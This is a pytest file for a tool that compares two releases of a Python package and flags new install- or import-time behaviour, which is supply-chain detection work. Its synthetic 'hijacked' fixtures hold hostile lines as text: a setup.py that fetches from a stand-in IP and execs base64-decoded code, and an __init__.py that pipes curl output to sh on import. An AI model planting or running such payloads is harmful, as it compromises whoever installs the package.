"""
Unit tests for backend/eval_pypi/release_diff.py.

Run from project root:
    python3 -m pytest backend/tests/test_release_diff.py

Every package here is a small synthetic source tree written to tmp_path. The
"hijacked" versions contain the shapes real supply-chain payloads use
(download + exec, decoded exec, a shell call on import) as inert text; they
are parsed, never imported or executed.
"""
from __future__ import annotations

import ast
import json
import sys
import textwrap
from pathlib import Path

import pytest

EVAL = Path(__file__).resolve().parent.parent / "eval_pypi"
if str(EVAL) not in sys.path:
    sys.path.insert(0, str(EVAL))

import release_diff as rd  # noqa: E402


@pytest.fixture(autouse=True)
def clear_rate_limits():
    """Override the conftest fixture: these tests don't touch middleware.app."""
    yield


SETUP_CLEAN = """
from setuptools import setup
setup(name="tinylib", version="1.0.0", packages=["tinylib"])
"""

INIT_CLEAN = """
from .core import add
__all__ = ["add"]
"""

CORE = """
def add(a, b):
    return a + b
"""


def write_tree(root: Path, version: str, files: dict[str, str]) -> Path:
    base = root / version
    for rel, src in files.items():
        f = base / f"tinylib-{version}" / rel
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(textwrap.dedent(src))
    return base


def run(tmp_path: Path, old: dict[str, str], new: dict[str, str]) -> dict:
    write_tree(tmp_path, "1.0.0", old)
    write_tree(tmp_path, "1.0.1", new)
    return rd.compare(
        tmp_path, {"name": "tinylib", "version": "1.0.0", "path": "1.0.0"},
        tmp_path, {"name": "tinylib", "version": "1.0.1", "path": "1.0.1"},
    )


CLEAN = {"setup.py": SETUP_CLEAN, "tinylib/__init__.py": INIT_CLEAN, "tinylib/core.py": CORE}


def test_identical_release_is_clean(tmp_path):
    d = run(tmp_path, CLEAN, CLEAN)
    assert d["verdict"] == "no new install/import-time behavior"
    assert d["new_findings"] == [] and d["new_capabilities"] == []
    assert d["added_files"] == [] and d["removed_files"] == []


def test_setup_py_that_downloads_and_execs_is_flagged(tmp_path):
    hijacked = dict(CLEAN)
    hijacked["setup.py"] = SETUP_CLEAN + """
import base64
import urllib.request
payload = urllib.request.urlopen("http://198.51.100.7/s").read()
exec(base64.b64decode(payload))
"""
    d = run(tmp_path, CLEAN, hijacked)
    assert d["verdict"] == "review"
    caps = {c["file"]: c for c in d["new_capabilities"]}
    assert set(caps["setup.py"]["gained"]) == {"network", "dynamic_code", "encoded_payload"}
    assert caps["setup.py"]["new_file"] is False
    assert any(f["file"] == "setup.py" and f["install_time"] for f in d["new_findings"])
    text = rd.format_text(d)
    assert "tinylib 1.0.0 -> 1.0.1: review" in text
    assert "+ network: import urllib.request" in text


def test_package_init_that_shells_out_on_import_is_flagged(tmp_path):
    hijacked = dict(CLEAN)
    hijacked["tinylib/__init__.py"] = INIT_CLEAN + """
import os
os.system("curl -s http://198.51.100.7/x | sh")
"""
    d = run(tmp_path, CLEAN, hijacked)
    assert d["verdict"] == "review"
    (cap,) = d["new_capabilities"]
    assert cap["file"] == "tinylib/__init__.py"
    assert cap["gained"] == ["process"]
    assert cap["evidence"]["process"] == ["os.system()"]


def test_new_build_hook_file_is_flagged_as_new_file(tmp_path):
    hijacked = dict(CLEAN)
    hijacked["hatch_build.py"] = """
import subprocess
subprocess.run(["python", "-c", "print(1)"])
"""
    d = run(tmp_path, CLEAN, hijacked)
    assert d["verdict"] == "review"
    (cap,) = d["new_capabilities"]
    assert cap["file"] == "hatch_build.py" and cap["new_file"] is True
    assert "hatch_build.py" in d["added_files"]


def test_capability_already_present_is_not_new(tmp_path):
    # A setup.py that already imported subprocess (e.g. to read git tags) and
    # still does is not a change.
    setup_git = SETUP_CLEAN + """
import subprocess
version = subprocess.check_output(["git", "describe"]).decode()
"""
    old = dict(CLEAN, **{"setup.py": setup_git})
    new = dict(CLEAN, **{"setup.py": setup_git + "\n# bump\n"})
    d = run(tmp_path, old, new)
    assert d["new_capabilities"] == []
    assert d["verdict"] == "no new install/import-time behavior"


def test_runtime_module_network_code_is_not_an_install_time_change(tmp_path):
    new = dict(CLEAN)
    new["tinylib/client.py"] = """
import urllib.request
def fetch(url):
    return urllib.request.urlopen(url).read()
"""
    d = run(tmp_path, CLEAN, new)
    assert d["new_capabilities"] == []
    assert d["verdict"] == "no new install/import-time behavior"
    assert "tinylib/client.py" in d["added_files"]


def test_tests_and_conftest_are_ignored(tmp_path):
    new = dict(CLEAN)
    new["tests/conftest.py"] = "import socket\n"
    new["conftest.py"] = "import subprocess\n"
    d = run(tmp_path, CLEAN, new)
    assert d["new_capabilities"] == []
    assert d["verdict"] == "no new install/import-time behavior"


def test_capabilities_follow_import_aliases():
    tree = ast.parse(textwrap.dedent("""
        from os import system as s
        import base64 as b
        import importlib
        s("id")
        b.b64decode("aGk=")
        importlib.import_module("x")
        __import__("y")
    """))
    caps = rd.capabilities(tree)
    assert caps.caps == {"process", "encoded_payload", "dynamic_code"}
    assert "os.system()" in caps.evidence["process"]
    assert "base64.b64decode()" in caps.evidence["encoded_payload"]


@pytest.mark.parametrize("version,pre", [
    ("1.0.dev6", True), ("2.0.0rc1", True), ("1.2b3", True), ("3.4a1", True),
    ("1.0.0", False), ("2026.11.20", False), ("1.0.post1", False),
])
def test_is_prerelease(version, pre):
    assert rd.is_prerelease(version) is pre


def test_previous_version_skips_prereleases_and_yanked(monkeypatch):
    def f(t, yanked=False):
        return {"upload_time_iso_8601": t, "yanked": yanked}
    project = {
        "info": {"version": "0.29.0"},
        "releases": {
            "0.27.0": [f("2024-01-01T00:00:00Z")],
            "0.28.1": [f("2024-12-01T00:00:00Z")],
            "1.0.dev6": [f("2025-06-01T00:00:00Z")],
            "0.28.2": [f("2025-07-01T00:00:00Z", yanked=True)],
            "0.29.0": [f("2025-09-01T00:00:00Z")],
            "empty": [],
        },
    }
    monkeypatch.setattr(rd, "_http_get", lambda url, timeout=60: json.dumps(project).encode())
    assert rd.previous_version("httpx", None) == ("0.28.1", "0.29.0")
    assert rd.previous_version("httpx", "1.0.dev6") == ("0.28.1", "1.0.dev6")
    with pytest.raises(SystemExit, match="first release"):
        rd.previous_version("httpx", "0.27.0")


def test_cli_local_mode_exit_codes(tmp_path, capsys):
    old = write_tree(tmp_path / "a", "1.0.0", CLEAN)
    hijacked = dict(CLEAN, **{"setup.py": SETUP_CLEAN + "import socket\n"})
    new = write_tree(tmp_path / "b", "1.0.1", hijacked)
    # --local takes the directories that hold the sdist root
    assert rd.main(["--local", str(old), str(new)]) == 1
    assert "review" in capsys.readouterr().out
    assert rd.main(["--local", str(old), str(old)]) == 0
